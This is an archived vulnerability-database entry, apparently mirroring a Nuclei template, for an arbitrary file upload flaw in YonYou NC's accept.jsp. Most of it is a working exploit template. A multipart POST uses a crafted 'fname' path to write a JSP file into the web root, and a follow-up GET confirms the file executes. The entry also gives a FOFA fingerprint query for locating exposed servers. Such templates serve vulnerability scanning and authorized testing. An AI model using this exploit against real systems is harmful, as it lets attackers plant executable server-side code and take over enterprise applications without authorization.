---
title: 'yonyou-nc-accept-fileupload: YonYou NC Accept Upload - Arbitray File Upload'
cve: ''
severity: 高危
type: ''
vendor: yonyou
product: YonYou NC
published: '2025-08-01'
poc: Public
language: yaml
source: https://github.com/projectdiscovery/nuclei-templates/blob/main/http/vulnerabilities/yonyou/yonyou-nc-accept-fileupload.yaml
biupoc_url: https://poc.biu.life/ti/6nRo5R8O_jB93Ex1NDV54e3qgtp6HFkwPsilSilJTZDi4HcPbgOpr4nfn2TSTa0I_5Q0uSfrDYNQbEkIERQ-2tPULVaGNHdE-T89CA-fN2HsLJBaVXg
references:
- https://github.com/chaitin/xray/blob/master/pocs/yonyou-nc-arbitrary-file-upload.yml
- https://www.greynoise.io/resources/noiseletter-february-2026
- https://github.com/SleepingBag945/dddd
- https://mygit.osfipin.com/release/121573780
- https://github.com/SleepingBag945/dddd/releases
- https://www.cnblogs.com/pursue-security/p/17775858.html
- https://github.com/j2ekim/YonyouNC_Tip
- https://www.cnblogs.com/pursue-security/p/17685120.html
- https://github.com/Chave0v0/YONYOU-TOOL
- https://www.cnblogs.com/spmonkey/p/18013613
---

# yonyou-nc-accept-fileupload: YonYou NC Accept Upload - Arbitray File Upload

> 数据来源：[BiuPoC](https://poc.biu.life/ti/6nRo5R8O_jB93Ex1NDV54e3qgtp6HFkwPsilSilJTZDi4HcPbgOpr4nfn2TSTa0I_5Q0uSfrDYNQbEkIERQ-2tPULVaGNHdE-T89CA-fN2HsLJBaVXg) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：高危
- **影响产品**：YonYou NC
- **收录日期**：2025-08-01
- **PoC 状态**：Public

## 描述

Arbitrary file upload vulnerability in UFIDA N C accept.jsp . An attacker can obtain website permissions through the vulnerability.

## PoC

```yaml
id: yonyou-nc-accept-fileupload

info:
  name: YonYou NC Accept Upload - Arbitray File Upload
  author: SleepingBag945
  severity: critical
  description: |
    Arbitrary file upload vulnerability in UFIDA N C accept.jsp . An attacker can obtain website permissions through the vulnerability.
  reference:
    - http://wiki.peiqi.tech/wiki/oa/%E7%94%A8%E5%8F%8BOA/%E7%94%A8%E5%8F%8B%20GRP-U8%20Proxy%20SQL%E6%B3%A8%E5%85%A5%20CNNVD-201610-923.html
    - https://mp.weixin.qq.com/s?__biz=MzkyMTMwNjU1Mg==&chksm=c184c6a1f6f34fb788437557f0e7708c74b16928e5973772db09b12067f10cf28b108701f67a&idx=1&lang=zh_CN&mid=2247488118&sn=16217c422eafc656df5fcacee9aa2153&token=857848930#rd
  classification:
    cpe: cpe:2.3:a:yonyou:ufida-nc:*:*:*:*:*:*:*:*
  metadata:
    verified: true
    max-request: 2
    vendor: yonyou
    product: ufida-nc
    fofa-query: icon_hash="1085941792"
  tags: yonyou,nc,intrusive,fileupload,vuln

http:
  - raw:
      - |
        POST /aim/equipmap/accept.jsp HTTP/1.1
        Host: {{Hostname}}
        Accept: */*
        Content-Type: multipart/form-data; boundary=---------------------------16314487820932200903769468567
        Accept-Encoding: gzip

        -----------------------------16314487820932200903769468567
        Content-Disposition: form-data; name="upload"; filename="{{randstr_1}}.txt"
        Content-Type: text/plain

        <% out.println("{{randstr_2}}"); %>
        -----------------------------16314487820932200903769468567
        Content-Disposition: form-data; name="fname"

        \webapps\nc_web\{{randstr_3}}.jsp
        -----------------------------16314487820932200903769468567--
      - |
        GET /{{randstr_3}}.jsp HTTP/1.1
        Host: {{Hostname}}
        Content-Type: application/x-www-form-urlencoded
        Accept-Encoding: gzip

    matchers:
      - type: dsl
        dsl:
          - "status_code_1 == 200"
          - "status_code_2 == 200 && contains(body_2,'{{randstr_2}}')"
        condition: and
# digest: 4b0a00483046022100ab7d37cd6efff6c254adc3d57db98531359299addced077e9c3bed0ab5d3e02b022100a04bed34c56a1f6bc6220014d3962cd4fbf797b3b0cc98f468a941ff94d65bc3:922c64590222798bb761d5b6d8e72950
```

独立文件：[`pocs/2025/2025_yonyou-nc-accept-fileupload-yonyou-nc-accept-upload-arbitray-file-upload.yaml`](../../pocs/2025/2025_yonyou-nc-accept-fileupload-yonyou-nc-accept-upload-arbitray-file-upload.yaml)


## 参考链接

- 来源：https://github.com/projectdiscovery/nuclei-templates/blob/main/http/vulnerabilities/yonyou/yonyou-nc-accept-fileupload.yaml
- https://github.com/chaitin/xray/blob/master/pocs/yonyou-nc-arbitrary-file-upload.yml
- https://www.greynoise.io/resources/noiseletter-february-2026
- https://github.com/SleepingBag945/dddd
- https://mygit.osfipin.com/release/121573780
- https://github.com/SleepingBag945/dddd/releases
- https://www.cnblogs.com/pursue-security/p/17775858.html
- https://github.com/j2ekim/YonyouNC_Tip
- https://www.cnblogs.com/pursue-security/p/17685120.html
- https://github.com/Chave0v0/YONYOU-TOOL
- https://www.cnblogs.com/spmonkey/p/18013613
